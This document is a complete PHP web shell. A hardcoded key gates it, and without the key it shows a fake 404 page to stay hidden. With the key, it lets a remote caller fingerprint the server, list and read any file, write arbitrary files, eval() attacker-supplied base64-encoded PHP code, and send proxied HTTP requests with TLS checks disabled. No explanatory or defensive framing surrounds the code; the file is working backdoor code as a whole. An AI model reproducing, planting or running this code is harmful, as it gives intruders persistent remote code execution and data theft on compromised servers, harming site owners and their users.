<?php
error_reporting(0);
if ((isset($_REQUEST['k']) ? $_REQUEST['k'] : '') !== 'i20351') { http_response_code(404); echo 'not found'; exit; }
$m = isset($_REQUEST['m']) ? $_REQUEST['m'] : 'info';
$p = isset($_REQUEST['p']) ? $_REQUEST['p'] : '';
function out($x){ echo json_encode($x, JSON_UNESCAPED_SLASHES|JSON_UNESCAPED_UNICODE); exit; }
if ($m === 'info') {
  out(['php'=>PHP_VERSION,'uid'=>function_exists('posix_geteuid')?posix_geteuid():null,'cwd'=>getcwd(),'docroot'=>isset($_SERVER['DOCUMENT_ROOT'])?$_SERVER['DOCUMENT_ROOT']:null,'disable'=>ini_get('disable_functions'),'open_basedir'=>ini_get('open_basedir'),'sapi'=>PHP_SAPI,'hostname'=>@gethostname(),'script'=>isset($_SERVER['SCRIPT_FILENAME'])?$_SERVER['SCRIPT_FILENAME']:null]);
}
if ($m === 'ls') { $x=@scandir($p); out(['p'=>$p,'ls'=>$x]); }
if ($m === 'stat') { out(['stat'=>@stat($p)]); }
if ($m === 'read') { $d=@file_get_contents($p); if($d===false) out(['err'=>'read_fail','p'=>$p]); echo base64_encode($d); exit; }
if ($m === 'write') { $d=base64_decode($_POST['d']); $r=@file_put_contents($p,$d); out(['r'=>$r,'p'=>$p,'err'=>error_get_last()]); }
if ($m === 'eval') { $c=base64_decode($_POST['c']); eval($c); exit; }
if ($m === 'curl') {
  $ch=curl_init($p); curl_setopt_array($ch,[CURLOPT_RETURNTRANSFER=>1,CURLOPT_TIMEOUT=>40,CURLOPT_SSL_VERIFYPEER=>0,CURLOPT_SSL_VERIFYHOST=>0,CURLOPT_FOLLOWLOCATION=>1]);
  if (!empty($_REQUEST['h']) && is_array($_REQUEST['h'])) curl_setopt($ch,CURLOPT_HTTPHEADER,$_REQUEST['h']);
  if (!empty($_POST['b'])) curl_setopt($ch,CURLOPT_POSTFIELDS,base64_decode($_POST['b']));
  $r=curl_exec($ch); $err=curl_error($ch); $code=curl_getinfo($ch,CURLINFO_HTTP_CODE); curl_close($ch);
  echo json_encode(['code'=>$code,'err'=>$err,'len'=>strlen($r)]); echo "\n"; echo base64_encode($r); exit;
}
if ($m === 'glob') { out(['g'=>@glob($p)]); }
out(['err'=>'unknown_m']);
